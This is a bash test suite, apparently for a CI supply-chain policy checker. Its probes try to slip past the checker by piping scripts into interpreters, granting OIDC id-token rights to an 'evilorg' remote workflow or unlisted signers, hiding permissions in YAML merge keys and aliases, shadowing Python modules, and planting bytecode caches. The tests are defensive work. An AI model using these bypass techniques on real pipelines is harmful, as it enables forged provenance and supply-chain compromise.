d=$(mk s9_tar); python3 -c 'import sys; d=sys.argv[1]; open(d+"/mytool","w").write("#!/usr/bin/env bash\necho x\n"); open(d+"/bin/mytool2","w").write("#!/usr/bin/env bash\necho x\n"); open(d+"/mylib","w").write("echo x\n"); open(d+"/bin/mylib","w").write("echo x\n"); open(d+"/mylib.txt","w").write("echo x\n")' "$d"; setfile "$d" bin/build-stage.sh "${S0}tar -xf x.tar\n"; edit_spec "$d" 'rows["bin/build-stage.sh"]["tools"]=["witness","bash","python3","exec","setsid","flock","eval","source","env","busybox","time"]; rows["bin/build-stage.sh"]["runs"]=["bin/build-apk.sh"]'; expect caught "AC1 script: tar not in tools" tree "$d"
d=$(mk s9_dotmytool); python3 -c 'import sys; d=sys.argv[1]; open(d+"/mytool","w").write("#!/usr/bin/env bash\necho x\n"); open(d+"/bin/mytool2","w").write("#!/usr/bin/env bash\necho x\n"); open(d+"/mylib","w").write("echo x\n"); open(d+"/bin/mylib","w").write("echo x\n"); open(d+"/mylib.txt","w").write("echo x\n")' "$d"; setfile "$d" bin/build-stage.sh "${S0}./mytool\n"; edit_spec "$d" 'rows["bin/build-stage.sh"]["tools"]=["witness","bash","python3","exec","setsid","flock","eval","source","env","busybox","time"]; rows["bin/build-stage.sh"]["runs"]=["bin/build-apk.sh"]'; expect caught "AC1 script: ./mytool, an unlisted executable at the root with a shebang (Sonnet 1 regression)" tree "$d"
d=$(mk s9_cdmytool); python3 -c 'import sys; d=sys.argv[1]; open(d+"/mytool","w").write("#!/usr/bin/env bash\necho x\n"); open(d+"/bin/mytool2","w").write("#!/usr/bin/env bash\necho x\n"); open(d+"/mylib","w").write("echo x\n"); open(d+"/bin/mylib","w").write("echo x\n"); open(d+"/mylib.txt","w").write("echo x\n")' "$d"; setfile "$d" bin/build-stage.sh "${S0}cd bin; ./mytool2\n"; edit_spec "$d" 'rows["bin/build-stage.sh"]["tools"]=["witness","bash","python3","exec","setsid","flock","eval","source","env","busybox","time"]; rows["bin/build-stage.sh"]["runs"]=["bin/build-apk.sh"]'; expect caught "AC1 script: cd bin; ./mytool2 (Sonnet 1)" tree "$d"
d=$(mk s9_bashlib); python3 -c 'import sys; d=sys.argv[1]; open(d+"/mytool","w").write("#!/usr/bin/env bash\necho x\n"); open(d+"/bin/mytool2","w").write("#!/usr/bin/env bash\necho x\n"); open(d+"/mylib","w").write("echo x\n"); open(d+"/bin/mylib","w").write("echo x\n"); open(d+"/mylib.txt","w").write("echo x\n")' "$d"; setfile "$d" bin/build-stage.sh "${S0}bash mylib\n"; edit_spec "$d" 'rows["bin/build-stage.sh"]["tools"]=["witness","bash","python3","exec","setsid","flock","eval","source","env","busybox","time"]; rows["bin/build-stage.sh"]["runs"]=["bin/build-apk.sh"]'; expect caught "AC1 script: bash mylib, an unlisted extension-less file (Sonnet 3)" tree "$d"
d=$(mk s9_bashdotlib); python3 -c 'import sys; d=sys.argv[1]; open(d+"/mytool","w").write("#!/usr/bin/env bash\necho x\n"); open(d+"/bin/mytool2","w").write("#!/usr/bin/env bash\necho x\n"); open(d+"/mylib","w").write("echo x\n"); open(d+"/bin/mylib","w").write("echo x\n"); open(d+"/mylib.txt","w").write("echo x\n")' "$d"; setfile "$d" bin/build-stage.sh "${S0}bash ./mylib\n"; edit_spec "$d" 'rows["bin/build-stage.sh"]["tools"]=["witness","bash","python3","exec","setsid","flock","eval","source","env","busybox","time"]; rows["bin/build-stage.sh"]["runs"]=["bin/build-apk.sh"]'; expect caught "AC1 script: bash ./mylib (Sonnet 3)" tree "$d"
d=$(mk s9_bashbinlib); python3 -c 'import sys; d=sys.argv[1]; open(d+"/mytool","w").write("#!/usr/bin/env bash\necho x\n"); open(d+"/bin/mytool2","w").write("#!/usr/bin/env bash\necho x\n"); open(d+"/mylib","w").write("echo x\n"); open(d+"/bin/mylib","w").write("echo x\n"); open(d+"/mylib.txt","w").write("echo x\n")' "$d"; setfile "$d" bin/build-stage.sh "${S0}bash bin/mylib\n"; edit_spec "$d" 'rows["bin/build-stage.sh"]["tools"]=["witness","bash","python3","exec","setsid","flock","eval","source","env","busybox","time"]; rows["bin/build-stage.sh"]["runs"]=["bin/build-apk.sh"]'; expect caught "AC1 script: bash bin/mylib (Sonnet 3)" tree "$d"
d=$(mk s9_bashtxt); python3 -c 'import sys; d=sys.argv[1]; open(d+"/mytool","w").write("#!/usr/bin/env bash\necho x\n"); open(d+"/bin/mytool2","w").write("#!/usr/bin/env bash\necho x\n"); open(d+"/mylib","w").write("echo x\n"); open(d+"/bin/mylib","w").write("echo x\n"); open(d+"/mylib.txt","w").write("echo x\n")' "$d"; setfile "$d" bin/build-stage.sh "${S0}bash mylib.txt\n"; edit_spec "$d" 'rows["bin/build-stage.sh"]["tools"]=["witness","bash","python3","exec","setsid","flock","eval","source","env","busybox","time"]; rows["bin/build-stage.sh"]["runs"]=["bin/build-apk.sh"]'; expect caught "AC1 script: bash mylib.txt (Sonnet 3)" tree "$d"
d=$(mk s9_catbash); python3 -c 'import sys; d=sys.argv[1]; open(d+"/mytool","w").write("#!/usr/bin/env bash\necho x\n"); open(d+"/bin/mytool2","w").write("#!/usr/bin/env bash\necho x\n"); open(d+"/mylib","w").write("echo x\n"); open(d+"/bin/mylib","w").write("echo x\n"); open(d+"/mylib.txt","w").write("echo x\n")' "$d"; setfile "$d" bin/build-stage.sh "${S0}cat mylib | bash\n"; edit_spec "$d" 'rows["bin/build-stage.sh"]["tools"]=["witness","bash","python3","exec","setsid","flock","eval","source","env","busybox","time"]; rows["bin/build-stage.sh"]["runs"]=["bin/build-apk.sh"]'; expect caught "AC1 script: cat mylib | bash (stdin to an interpreter)" tree "$d"
d=$(mk s9_bashc); python3 -c 'import sys; d=sys.argv[1]; open(d+"/mytool","w").write("#!/usr/bin/env bash\necho x\n"); open(d+"/bin/mytool2","w").write("#!/usr/bin/env bash\necho x\n"); open(d+"/mylib","w").write("echo x\n"); open(d+"/bin/mylib","w").write("echo x\n"); open(d+"/mylib.txt","w").write("echo x\n")' "$d"; setfile "$d" bin/build-stage.sh "${S0}bash -c id\n"; edit_spec "$d" 'rows["bin/build-stage.sh"]["tools"]=["witness","bash","python3","exec","setsid","flock","eval","source","env","busybox","time"]; rows["bin/build-stage.sh"]["runs"]=["bin/build-apk.sh"]'; expect caught "AC1 script: bash -c with program text" tree "$d"
d=$(mk s9_py_c); python3 -c 'import sys; d=sys.argv[1]; open(d+"/mytool","w").write("#!/usr/bin/env bash\necho x\n"); open(d+"/bin/mytool2","w").write("#!/usr/bin/env bash\necho x\n"); open(d+"/mylib","w").write("echo x\n"); open(d+"/bin/mylib","w").write("echo x\n"); open(d+"/mylib.txt","w").write("echo x\n")' "$d"; setfile "$d" bin/build-stage.sh "${S0}python3 -c pass\n"; edit_spec "$d" 'rows["bin/build-stage.sh"]["tools"]=["witness","bash","python3","exec","setsid","flock","eval","source","env","busybox","time"]; rows["bin/build-stage.sh"]["runs"]=["bin/build-apk.sh"]'; expect caught "AC1 script: python3 -c with program text" tree "$d"
d=$(mk s9_pystdin); python3 -c 'import sys; d=sys.argv[1]; open(d+"/mytool","w").write("#!/usr/bin/env bash\necho x\n"); open(d+"/bin/mytool2","w").write("#!/usr/bin/env bash\necho x\n"); open(d+"/mylib","w").write("echo x\n"); open(d+"/bin/mylib","w").write("echo x\n"); open(d+"/mylib.txt","w").write("echo x\n")' "$d"; setfile "$d" bin/build-stage.sh "${S0}python3 < mylib\n"; edit_spec "$d" 'rows["bin/build-stage.sh"]["tools"]=["witness","bash","python3","exec","setsid","flock","eval","source","env","busybox","time"]; rows["bin/build-stage.sh"]["runs"]=["bin/build-apk.sh"]'; expect caught "AC1 script: python3 reading its program from a redirect" tree "$d"
d=$(mk s9_ok_exact); python3 -c 'import sys; d=sys.argv[1]; open(d+"/mytool","w").write("#!/usr/bin/env bash\necho x\n"); open(d+"/bin/mytool2","w").write("#!/usr/bin/env bash\necho x\n"); open(d+"/mylib","w").write("echo x\n"); open(d+"/bin/mylib","w").write("echo x\n"); open(d+"/mylib.txt","w").write("echo x\n")' "$d"; setfile "$d" bin/build-stage.sh "${S0}bash bin/build-apk.sh\n"; edit_spec "$d" 'rows["bin/build-stage.sh"]["tools"]=["witness","bash","python3","exec","setsid","flock","eval","source","env","busybox","time"]; rows["bin/build-stage.sh"]["runs"]=["bin/build-apk.sh"]'; expect ok "AC1 script: control: bash with the exact listed path" tree "$d"
d=$(mk s9_ok_dot); python3 -c 'import sys; d=sys.argv[1]; open(d+"/mytool","w").write("#!/usr/bin/env bash\necho x\n"); open(d+"/bin/mytool2","w").write("#!/usr/bin/env bash\necho x\n"); open(d+"/mylib","w").write("echo x\n"); open(d+"/bin/mylib","w").write("echo x\n"); open(d+"/mylib.txt","w").write("echo x\n")' "$d"; setfile "$d" bin/build-stage.sh "${S0}bash ./bin/build-apk.sh\n"; edit_spec "$d" 'rows["bin/build-stage.sh"]["tools"]=["witness","bash","python3","exec","setsid","flock","eval","source","env","busybox","time"]; rows["bin/build-stage.sh"]["runs"]=["bin/build-apk.sh"]'; expect ok "AC1 script: control: bash with the exact listed path and a leading ./" tree "$d"
d=$(mk s9_ok_cmd); python3 -c 'import sys; d=sys.argv[1]; open(d+"/mytool","w").write("#!/usr/bin/env bash\necho x\n"); open(d+"/bin/mytool2","w").write("#!/usr/bin/env bash\necho x\n"); open(d+"/mylib","w").write("echo x\n"); open(d+"/bin/mylib","w").write("echo x\n"); open(d+"/mylib.txt","w").write("echo x\n")' "$d"; setfile "$d" bin/build-stage.sh "${S0}bin/build-apk.sh x\n"; edit_spec "$d" 'rows["bin/build-stage.sh"]["tools"]=["witness","bash","python3","exec","setsid","flock","eval","source","env","busybox","time"]; rows["bin/build-stage.sh"]["runs"]=["bin/build-apk.sh"]'; expect ok "AC1 script: control: the exact listed path at command position" tree "$d"
probe mytool "./mytool" "the real bin/chain-hostile-step.sh running ./mytool (an unlisted root executable with a shebang), its sha256 updated (Sonnet 1)" \
  "printf '#!/usr/bin/env bash\\necho x\\n' > mytool; chmod +x mytool; printf './mytool\\n' >> bin/chain-hostile-step.sh"
probe bashlib "mylib" "the real bin/chain-hostile-step.sh running bash mylib, its sha256 updated (Sonnet 3)" \
  "printf 'echo x\\n' > mylib; printf 'bash mylib\\n' >> bin/chain-hostile-step.sh"
# ---- Opus #249 r-final: the signer rule is a CLOSED ALLOW-LIST, not a scan ----
# (B1) build configuration outside bin/ and .github/ is a closed list (rule 61: .goreleaser.yaml and the Dockerfiles are gone; their key-set and hook probes went with them)
probe cfgnew    .ko.yaml "a new, unlisted build file (.ko.yaml)" "printf 'defaultBaseImage: scratch\n' > .ko.yaml"
# (B2) a job may hold id-token: write only if .github/policy/id-token-jobs.json lists it (workflow, job): remote reusable-workflow signers and
# in-process libraries need the token, so the list covers them structurally
IDJ='  probe-job:\n    runs-on: ubuntu-24.04\n    permissions:\n      id-token: write\n      contents: read\n'
probe remote    "ci.yml job probe-job" "a ci.yml job calling a remote reusable workflow with id-token: write" \
  "printf '  probe-job:\n    permissions:\n      id-token: write\n    uses: evilorg/prov-gen/.github/workflows/generator.yml@0123456789abcdef0123456789abcdef01234567\n' >> .github/workflows/ci.yml"
probe ghscript  "ci.yml job probe-job" "actions/github-script calling @actions/attest attestProvenance with id-token: write" \
  "printf '$IDJ    steps:\n      - uses: actions/github-script@60a0d83039c74a4aee543508d2ffcb1c3799cdea # v7.0.1\n        with:\n          script: require(\"@actions/attest\").attestProvenance({})\n' >> .github/workflows/ci.yml"
probe newjob    "ci.yml job probe-job" "a new ci.yml job holding id-token: write" "printf '$IDJ    steps:\n      - run: true\n' >> .github/workflows/ci.yml"
probe compcall  "ci.yml job probe-job" "a ci.yml job with id-token: write that runs a local composite action" \
  "mkdir -p .github/actions/plain; printf 'name: plain\nruns:\n  using: composite\n  steps:\n    - run: true\n      shell: bash\n' > .github/actions/plain/action.yml; printf '$IDJ    steps:\n      - uses: ./.github/actions/plain\n' >> .github/workflows/ci.yml"
probe wfperm    "ci.yml job" "workflow-level permissions id-token: write added to ci.yml (every job without its own permissions inherits it)" \
  "python3 -c 'p=\".github/workflows/ci.yml\";t=open(p).read();import re;t=re.sub(\"    permissions:\n(      .*\n)+\",\"\",t,count=1);t=t.replace(\"permissions:\n  contents: read\n\",\"permissions:\n  contents: read\n  id-token: write\n\",1);open(p,\"w\").write(t)'"
# Sonnet verify of b89b783: a signer OUTSIDE the scanned directories, and one in another repository: keyless signing needs the job's OIDC
# token, so both are closed by the id-token list (the job that would run them is not on it)
probe scriptsq  "ci.yml job probe-job" "a ci.yml job with id-token: write running scripts/q.sh (outside bin/ and .github/) that signs provenance" \
  "mkdir -p scripts; printf 'cosign attest --type slsaprovenance --predicate p.json x\n' > scripts/q.sh; printf '$IDJ    steps:\n      - run: bash scripts/q.sh\n' >> .github/workflows/ci.yml"
probe otherrepo "ci.yml job probe-job" "a ci.yml job with id-token: write calling other/repo/.github/workflows/sign.yml@<sha>" \
  "printf '  probe-job:\n    permissions:\n      id-token: write\n    uses: other/repo/.github/workflows/sign.yml@0123456789abcdef0123456789abcdef01234567\n' >> .github/workflows/ci.yml"
# Opus r3 B1: a signer STEP added to a job that is already on the id-token list is seen by the signer table (@actions/attest in-process)
GHS='      - uses: actions/github-script@60a0d83039c74a4aee543508d2ffcb1c3799cdea # v7.0.1\n        with:\n          script: require(\x27@actions/attest\x27).attestProvenance()\n'
probe listedjob "scorecard.yml signs provenance" "actions/github-script calling attestProvenance added to scorecard.yml's listed analysis job" \
  "python3 -c 'import sys;p=\".github/workflows/scorecard.yml\";t=open(p).read();i=t.index(\"    steps:\n\")+len(\"    steps:\n\");t=t[:i]+sys.argv[1].encode().decode(\"unicode_escape\")+t[i:];open(p,\"w\").write(t)' '$GHS'"
# Sonnet r3 G1: the same signer step in another listed job (v0.4 part 2: ci.yml's candidate job, which took the id-token of scan.yml's scanning)
probe listedjob2 "ci.yml signs provenance" "actions/github-script calling attestProvenance added to ci.yml's listed candidate job" \
  "python3 -c 'import sys;p=\".github/workflows/ci.yml\";t=open(p).read();i=t.index(\"  candidate:\");i=t.index(\"    steps:\n\",i)+len(\"    steps:\n\");t=t[:i]+sys.argv[1].encode().decode(\"unicode_escape\")+t[i:];open(p,\"w\").write(t)' '$GHS'"
# Sonnet r3 G3: a YAML merge key inside permissions would hide id-token: write from a reader that does not merge
probe mergejob  "merge key" "a job whose permissions use a << merge key carrying id-token: write" \
  "printf '  probe-job:\n    runs-on: ubuntu-24.04\n    permissions:\n      <<: {id-token: write}\n    steps:\n      - run: true\n' >> .github/workflows/ci.yml"
probe mergewf   "merge key" "workflow-level permissions with a << merge key carrying id-token: write" \
  "python3 -c 'p=\".github/workflows/ci.yml\";t=open(p).read();import re;t=re.sub(\"    permissions:\n(      .*\n)+\",\"\",t,count=1);t=t.replace(\"permissions:\n  contents: read\n\",\"permissions:\n  contents: read\n  <<: {id-token: write}\n\",1);open(p,\"w\").write(t)'"
# Sonnet r3: build flags/env that run a tool, and the dockers / nfpms / includes sections, are outside the closed key set (hash re-edited)
# Sonnet r4 S1: a merge key at job or workflow level can supply permissions a reader that does not merge never sees
probe mergeanchorjob "merge key" "an anchor x-d: &d {permissions: {id-token: write}} merged into ci.yml job ci with <<: *d" \
  "python3 -c 'p=\".github/workflows/ci.yml\";t=open(p).read();t=t.replace(\"\njobs:\n\",\"\nx-d: &d {permissions: {id-token: write}}\njobs:\n\",1);t=t.replace(\"\n  ci:\n\",\"\n  ci:\n    <<: *d\n\",1);open(p,\"w\").write(t)'"
probe mergewfkey "merge key" "a workflow-level << merge key that supplies permissions to ci.yml" \
  "python3 -c 'p=\".github/workflows/ci.yml\";t=open(p).read();import re;t=re.sub(\"    permissions:\n(      .*\n)+\",\"\",t,count=1);t=t.replace(\"\njobs:\n\",\"\nx-p: &p {permissions: {id-token: write}}\n<<: *p\njobs:\n\",1);open(p,\"w\").write(t)'"
# Opus r5 M: one structural rule, any merge key or !!merge tag at any depth of any workflow or composite action
probe mergejobs  "merge key" "a << in the jobs: mapping that adds a whole job" \
  "python3 -c 'p=\".github/workflows/ci.yml\";t=open(p).read();t=t.replace(\"\njobs:\n\",\"\njobs:\n  <<: {evil: {runs-on: ubuntu-24.04, permissions: {id-token: write}, steps: [{run: \\\"true\\\"}]}}\n\",1);open(p,\"w\").write(t)'"
probe mergetag   "merge key" "a !!merge x: key at job level" \
  "python3 -c 'p=\".github/workflows/ci.yml\";t=open(p).read();t=t.replace(\"\n  ci:\n\",\"\n  ci:\n    !!merge x: {permissions: {id-token: write}}\n\",1);open(p,\"w\").write(t)'"
probe mergematrix "merge key" "a << inside a strategy matrix" "printf '  probe-m:\n    runs-on: ubuntu-24.04\n    strategy:\n      matrix:\n        <<: {os: [a]}\n    steps:\n      - run: true\n' >> .github/workflows/ci.yml"
probe mergecomplex "merge key" "a complex key ? << at job level" \
  "python3 -c 'p=\".github/workflows/ci.yml\";t=open(p).read();t=t.replace(\"\n  ci:\n\",\"\n  ci:\n    ? <<\n    : {permissions: {id-token: write}}\n\",1);open(p,\"w\").write(t)'"
probe mergelist  "merge key" "a << with a list of anchors" \
  "python3 -c 'p=\".github/workflows/ci.yml\";t=open(p).read();t=t.replace(\"\njobs:\n\",\"\nx-a: &a {permissions: {id-token: write}}\nx-b: &b {timeout-minutes: 5}\njobs:\n\",1);t=t.replace(\"\n  ci:\n\",\"\n  ci:\n    <<: [*a, *b]\n\",1);open(p,\"w\").write(t)'"
probe mergeaction "merge key" "a << in a composite action" "mkdir -p .github/actions/mrg; printf 'name: m\nruns:\n  using: composite\n  steps:\n    - <<: {run: echo x}\n      shell: bash\n' > .github/actions/mrg/action.yml"
# Sonnet r5: the exact anchored hidden job merged with `<<: *d` as the first line under jobs:
probe mergehidden "merge key" "an anchored hidden job (x-d: &d {hidden: {...id-token: write...}}) merged by <<: *d under jobs:" \
  "python3 -c 'p=\".github/workflows/ci.yml\";t=open(p).read();t=t.replace(\"\njobs:\n\",\"\nx-d: &d {hidden: {runs-on: ubuntu-24.04, permissions: {id-token: write}, steps: [{run: \\\"true\\\"}]}}\njobs:\n  <<: *d\n\",1);open(p,\"w\").write(t)'"
# Sonnet r5: case variants of write / write-all hold the token as far as this check is concerned
probe idWrite   "ci.yml job probe-job holds id-token" "a job with id-token: Write (capitalised)" "printf '  probe-job:\n    runs-on: ubuntu-24.04\n    permissions:\n      id-token: Write\n    steps:\n      - run: true\n' >> .github/workflows/ci.yml"
probe idWriteAll "ci.yml job probe-job holds id-token" "a job with permissions: Write-All" "printf '  probe-job:\n    runs-on: ubuntu-24.04\n    permissions: Write-All\n    steps:\n      - run: true\n' >> .github/workflows/ci.yml"
# Opus r6 L1: a composite action anywhere in the repository is judged (signers and merge keys), not only under .github/actions/
AUD=".github/""agent"   # (split: REQ-AUD-18 AC1 keeps the auditor directory's literal path out of files outside it)
ACT_SIGN='name: a\nruns:\n  using: composite\n  steps:\n    - run: cosign attest-blob --yes --type slsaprovenance --predicate p.json x\n      shell: bash\n'
probe actbin   "bin/act/action.yml" "a composite action at bin/act/action.yml that signs provenance" "mkdir -p bin/act; printf '$ACT_SIGN' > bin/act/action.yml"
probe actaud   "agent/act/action.yml" "a composite action under the auditor directory that signs provenance" "mkdir -p $AUD/act; printf '$ACT_SIGN' > $AUD/act/action.yml"
probe actroot  "action.yaml" "a root action.yaml that signs provenance" "printf '$ACT_SIGN' > action.yaml"
probe actmerge "bin/act2/Action.yml" "a << merge key in a composite action at bin/act2/Action.yml" "mkdir -p bin/act2; printf 'name: m\nruns:\n  using: composite\n  steps:\n    - <<: {run: echo x}\n      shell: bash\n' > bin/act2/Action.yml"
# Opus r6 L2: a composite action that does not parse is a finding, not skipped
probe actunparse "m4/action.yml" "a composite action with a second YAML document (it does not parse as one)" "mkdir -p .github/actions/m4; printf 'name: m\nruns:\n  using: composite\n  steps:\n    - <<: {run: echo x}\n      shell: bash\n---\nx: 1\n' > .github/actions/m4/action.yml"
# Sonnet r6: compiled-code names match case-insensitively
probe pycupper "bin/x/a.PYC" "a bin/x/a.PYC" "mkdir -p bin/x; printf '\\0' > bin/x/a.PYC"
probe cacheupper "bin/__PYCACHE__" "a bin/__PYCACHE__ directory" "mkdir -p bin/__PYCACHE__; printf '\\0' > bin/__PYCACHE__/m.txt"
probe soupper  "bin/y.SO" "a bin/y.SO" "printf '\\0' > bin/y.SO"
# Sonnet r6: an alias bomb with a merge key at its base: the merge-key walk visits each node once, finishes quickly, and still refuses it
d=$(tracked_copy bomb); python3 - "$d/.github/workflows/ci.yml" <<'PYB'
import sys
p = sys.argv[1]; t = open(p).read()
bomb = "x-b0: &b0 {<<: {k: v}}\n" + "".join("x-b%d: &b%d [%s]\n" % (i, i, ", ".join(["*b%d" % (i - 1)] * 9)) for i in range(1, 10))
open(p, "w").write(t.replace("\njobs:\n", "\n" + bomb + "jobs:\n", 1))
PYB
bout=$(python3 - "$work/judge.py" "$d" <<'PYT'
import os, subprocess, sys
try:
    r = subprocess.run([sys.executable, sys.argv[1], "tree", sys.argv[2]], capture_output=True, text=True, timeout=120, env=os.environ)
    print("rc=%d %s" % (r.returncode, r.stdout[:300]))
except subprocess.TimeoutExpired:
    print("TIMEOUT")
PYT
)
case "$bout" in *TIMEOUT*) failn=$((failn + 1)); echo "FAIL an alias bomb hung the merge-key walk";;
  rc=1*"merge key"*) pass=$((pass + 1)); echo "ok   an alias bomb with a merge key at its base is walked once per node, finishes, and is refused";;
  *) failn=$((failn + 1)); echo "FAIL an alias bomb was not refused: ${bout:0:200}";; esac
# Opus r3 L2: a workflow the id-token check cannot parse fails closed (here next to a new id-token job)
probe unparsed  "supply-chain.yml" "supply-chain.yml that does not parse, holding a new id-token job" "printf '$IDJ    steps:\n      - run: true\n  broken: [\n' >> .github/workflows/supply-chain.yml"
probe stale     "scorecard.yml job analysis" "a listed job that no longer holds id-token: write (a stale entry)" "sed -i.bak '/id-token: write/d' .github/workflows/scorecard.yml; rm -f .github/workflows/scorecard.yml.bak"
# (the shadowed module must be one bin/chain-verify.py imports: it was fractions until the certificate and timestamp code went, and a control that shadows an unimported module proves nothing)
# the isolation really works: with a bin/shutil.py that prints a marker on import, `python3 -I bin/chain-verify.py --help` runs the
# real module (no marker, usage printed) while plain `python3 bin/chain-verify.py --help` is shadowed (the control: the probe bites)
iso="$work/iso"; rm -rf "$iso"; mkdir -p "$iso/bin" "$iso/.github/policy"; cp "$root"/bin/chain-verify.py "$root"/bin/chain_common.py "$root"/bin/chain_hostile.py "$root"/bin/chain_items.py "$iso/bin/"
cp "$root/.github/policy/chain-scripts.json" "$iso/.github/policy/"
printf 'print("SHADOW-MARKER-%s")\nfrom shutil import *\n' "$$" > "$iso/bin/shutil.py"
rc=0; out=$(cd "$iso" && python3 -I bin/chain-verify.py --help 2>&1) || rc=$?
case "$out" in *SHADOW-MARKER*) failn=$((failn + 1)); echo "FAIL python3 -I bin/chain-verify.py imported bin/shutil.py (not isolated)";;
  *usage:*) [ "$rc" = 0 ] && { pass=$((pass + 1)); echo "ok   python3 -I bin/chain-verify.py ignores a bin/shutil.py and runs (usage printed)"; } || { failn=$((failn + 1)); echo "FAIL python3 -I bin/chain-verify.py --help exit $rc"; };;
  *) failn=$((failn + 1)); echo "FAIL python3 -I bin/chain-verify.py --help did not run: ${out:0:200}";; esac
rc=0; out=$(cd "$iso" && python3 bin/chain-verify.py --help 2>&1) || rc=$?
case "$out" in *SHADOW-MARKER*) pass=$((pass + 1)); echo "ok   control: without -I the same bin/shutil.py IS imported (the probe bites)";; *) failn=$((failn + 1)); echo "FAIL control: without -I the marker did not appear";; esac
# Opus r5 B1: the helper modules are compiled from their source, never from a bytecode cache. An UNCHECKED-HASH
# bin/__pycache__/chain_common.<tag>.pyc that prints a marker must not run
rm -f "$iso/bin/shutil.py"
python3 - "$iso/bin" <<'PYC'
import os, py_compile, sys, tempfile
b = sys.argv[1]
for name in ("chain_common", "chain_hostile", "chain_items"):
    src = open(os.path.join(b, name + ".py")).read()
    with tempfile.NamedTemporaryFile("w", suffix=".py", delete=False) as t:
        t.write('print("MARKER-PYC-%s")\n' % name.upper() + src)
    cache = os.path.join(b, "__pycache__", "%s.%s.pyc" % (name, sys.implementation.cache_tag))
    os.makedirs(os.path.dirname(cache), exist_ok=True)
    py_compile.compile(t.name, cfile=cache, invalidation_mode=py_compile.PycInvalidationMode.UNCHECKED_HASH)
    os.unlink(t.name)
PYC
rc=0; out=$(cd "$iso" && python3 -I -B bin/chain-verify.py --help 2>&1) || rc=$?
case "$out" in *MARKER-PYC*) failn=$((failn + 1)); echo "FAIL python3 -I -B bin/chain-verify.py ran a bytecode cache instead of the hashed source";;
  *usage:*) pass=$((pass + 1)); echo "ok   an unchecked-hash bin/__pycache__ copy of the helper modules is never run (the hashed source is compiled)";;
  *) failn=$((failn + 1)); echo "FAIL python3 -I -B bin/chain-verify.py --help did not run with a pyc present: ${out:0:200}";; esac
# no `X | grep -q` pipeline in a chain suite: under pipefail grep's early exit can SIGPIPE the writer and fail a case that matched
quiet_pipes() {  # quiet_pipes FILE... -> prints FILE:LINE of each pipe into a quiet grep (-q, --quiet, --silent; continued lines joined)
  python3 - "$@" <<'PYQ'
import re, sys
QUIET = re.compile(r"(?<!\|)\|(?!\|)\s*grep\b[^|\n]*\s(-[A-Za-z]*q[A-Za-z]*|--quiet|--silent)\b")
for f in sys.argv[1:]:
    text = re.sub(r"\\\n\s*", " ", open(f).read())
    for i, l in enumerate(text.split("\n"), 1):
        if not l.lstrip().startswith("#") and QUIET.search(l): print("%s:%d" % (f, i))
PYQ
}
qp=$(quiet_pipes "$root"/bin/chain-*-test.sh)
if [ -z "$qp" ]; then pass=$((pass + 1)); echo "ok   no chain suite pipes into grep -q (pipefail + SIGPIPE)"; else failn=$((failn + 1)); echo "FAIL a chain suite pipes into grep -q: $qp"; fi
G=grep; printf 'x | %s --quiet y\n' "$G" > "$work/qp1.sh"; printf 'printf x \\\n  | %s -qF y\n' "$G" > "$work/qp2.sh"
[ -n "$(quiet_pipes "$work/qp1.sh")" ] && { pass=$((pass + 1)); echo "ok   the pipe lint catches grep --quiet"; } || { failn=$((failn + 1)); echo "FAIL the pipe lint missed grep --quiet"; }
[ -n "$(quiet_pipes "$work/qp2.sh")" ] && { pass=$((pass + 1)); echo "ok   the pipe lint catches a pipe continued with a backslash (and -qF)"; } || { failn=$((failn + 1)); echo "FAIL the pipe lint missed a continued pipe"; }
# only TRACKED files are judged: an untracked file with a signer in a working copy is not part of what CI checks out
g="$work/gitcopy"; rm -rf "$g"; cp -R "$REAL" "$g"; ( cd "$g" && git init -q . && git add -A && git -c user.name=t -c user.email=t@t -c commit.gpgsign=false commit -qm c )
printf 'cosign attest --type slsaprovenance x\n' > "$g/bin/untracked-signer.sh"
expect ok "an UNTRACKED file holding a signer is not in the tracked copy CI judges" tree "$(tracked_copy fromgit "$g")"
mkdir -p "$g/docs"; printf 'key: value\n' > "$g/docs/ordinary.yaml"; ( cd "$g" && git add docs/ordinary.yaml )
if [ -f "$(tracked_copy ordinary "$g")/docs/ordinary.yaml" ]; then
  pass=$((pass + 1)); echo "ok   001-AC1 an ordinary tracked YAML file is in the tracked copy"
else failn=$((failn + 1)); echo "FAIL 001-AC1 an ordinary tracked YAML file is missing from the tracked copy"; fi
# REQ-REL-017-AC2 (the tag gate, formerly Codex #249 r6 R8): release.yml starts only on the owner's signed tag, and its first job verify holds nothing but read rights (contents, checks, packages: no
# id-token, no environment, no secret) and needs nothing; every other job of the tag path except Build (build-apk and build-assemble, which run beside verify and hold nothing) reaches verify through needs, directly or through the jobs it needs (sign needs exactly build-assemble and verify), so no job that holds a key, a secret,
# an environment or a write token starts before verify has passed. Not on the tag path, and so not reaching verify: rebuild-apk and rebuild-assemble, which run in snapshot mode only
# (`if: ${{ inputs.mode == 'snapshot' }}`). check-govulncheck builds govulncheck from the committed module for the Check job: it holds no credential (contents read only, no environment, no secret, no
# identity token), which the case asserts, so a job that does hold one cannot hide behind it.
cat > "$work/tagguard.py" <<'PY'
import sys, yaml
NO_CREDENTIAL = {"check-govulncheck"}
SNAPSHOT_ONLY = {"rebuild-apk", "rebuild-assemble"}
BUILD = {"build-apk", "build-assemble"}      # run beside verify and hold nothing: GitHub skips every job after a skipped job, and verify is skipped in snapshot mode
d = yaml.load(open(sys.argv[1]).read(), Loader=yaml.BaseLoader); jobs = d.get("jobs") or {}
def needs(j):
    n = (jobs.get(j) or {}).get("needs") or []
    return [n] if isinstance(n, str) else list(n)
def reaches(j, seen=()):
    return any(x == "verify" or (x not in seen and reaches(x, seen + (j,))) for x in needs(j))
bad = []
on = d.get("on") or d.get(True) or {}
if set(on) - {"workflow_dispatch"} != {"push", "workflow_call"} or set(on.get("push") or {}) != {"tags"} or list(((on.get("workflow_dispatch") or {}).get("inputs") or {})) not in ([], ["branch"]): bad.append("release.yml must start on a tag push and workflow_call only (and the hotfix start's one workflow_dispatch input, branch)")
if "verify" not in jobs: bad.append("there is no job verify")
else:
    v = jobs["verify"]
    if list(jobs)[0] != "verify": bad.append("verify is not the first job")
    if needs("verify"): bad.append("verify needs another job")
    if v.get("permissions") != {"contents": "read", "checks": "read", "packages": "read"}: bad.append("verify must hold exactly contents, checks and packages read, found %s" % v.get("permissions"))
    if v.get("environment") or v.get("secrets") or "secrets." in str(v) or "id-token" in str(v): bad.append("verify holds an environment, a secret or an identity token")
    for j in jobs:
        if j != "verify" and j not in SNAPSHOT_ONLY and j not in BUILD and j not in ("hotfix-check", "sign-tag", "cut") and not reaches(j): bad.append("%s does not need verify, directly or through the jobs it needs" % j)
